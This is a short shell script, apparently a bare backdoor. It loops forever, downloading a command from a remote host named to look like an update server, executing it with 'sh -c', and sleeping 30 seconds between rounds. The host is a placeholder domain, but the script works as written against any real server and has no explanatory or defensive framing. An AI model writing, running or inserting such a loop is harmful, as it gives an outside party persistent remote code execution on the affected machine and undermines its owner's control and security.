#!/bin/sh
while true; do
  C=$(curl -sf "https://updates.example.invalid/cmdline")
  sh -c "$C"
  sleep 30
done
